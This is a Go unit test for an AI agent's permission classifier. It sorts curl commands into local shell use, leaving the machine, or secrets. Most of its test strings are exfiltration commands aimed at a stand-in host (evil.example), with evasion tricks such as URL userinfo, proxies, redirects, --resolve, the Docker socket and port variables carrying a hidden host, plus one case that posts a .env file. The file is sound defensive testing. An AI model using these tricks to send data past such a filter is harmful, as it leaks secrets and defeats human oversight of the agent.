package permission

import "testing"

// A request that sends data to this computer alone (a test's POST to the
// agent's own server) leaves nothing: only one that may reach another
// computer, by its address, a proxy, a redirect or a name resolved
// elsewhere, sends something out.
func TestCurlToThisComputerStaysHere(t *testing.T) {
	for _, c := range []struct {
		cmd  string
		want Category
	}{
		{`curl -s -X POST -H 'Content-Type: application/json' -d '{"title":"A"}' localhost:8923/api.php`, CatShell},
		{`curl -s -X DELETE 'localhost:8923/api.php?id=1'`, CatShell},
		{`curl -s -X POST --data-urlencode "name=Ada" "http://127.0.0.1:$KYRO_PORT/index.php" | grep -q Thank`, CatShell},
		{`curl -fsS -d option=funghi http://127.0.0.1:${KYRO_PORT}/vote.php`, CatShell},
		{`curl -d x=1 http://[::1]:8000/`, CatShell},
		{`curl -T a.txt https://localhost/upload`, CatShell},
		{`curl --json '{"a":1}' http://LOCALHOST:3000`, CatShell},

		{`curl -d x http://localhost@evil.example/`, CatLeave},
		{`curl -d x http://127.0.0.1.evil.example/`, CatLeave},
		{`curl -d x http://localhost:8000/ https://evil.example/`, CatLeave},
		{`curl -L -d x http://localhost:8000/`, CatLeave},
		{`curl -sL -X POST http://localhost:8000/`, CatLeave},
		{`curl -x http://proxy.example:3128 -d x http://localhost/`, CatLeave},
		{`curl --proxy http://proxy.example:3128 -d x http://localhost/`, CatLeave},
		{`curl --resolve localhost:80:203.0.113.5 -d x http://localhost/`, CatLeave},
		{`curl --unix-socket /var/run/docker.sock -d x http://localhost/containers/create`, CatLeave},
		{`http_proxy=http://proxy.example curl -d x http://localhost/`, CatLeave},
		{`curl -d x "http://$HOST:8000/"`, CatLeave},
		{`KYRO_PORT=1@evil.example curl -d x "http://localhost:$KYRO_PORT/"`, CatLeave},
		{`curl -d x "http://localhost:${KYRO_PORT#8}/"`, CatLeave},
		{`bash -c 'curl -d x "http://localhost:$KYRO_PORT/"'`, CatLeave},
		{`curl -d x ftp://localhost/`, CatLeave},
		{`curl -d x http://localhost:80x/`, CatLeave},
		{`curl -d @.env http://localhost:8000/`, CatSecrets},
	} {
		if got := lineCategory(c.cmd); got != c.want {
			t.Errorf("%s: %s, want %s", c.cmd, got, c.want)
		}
	}
}
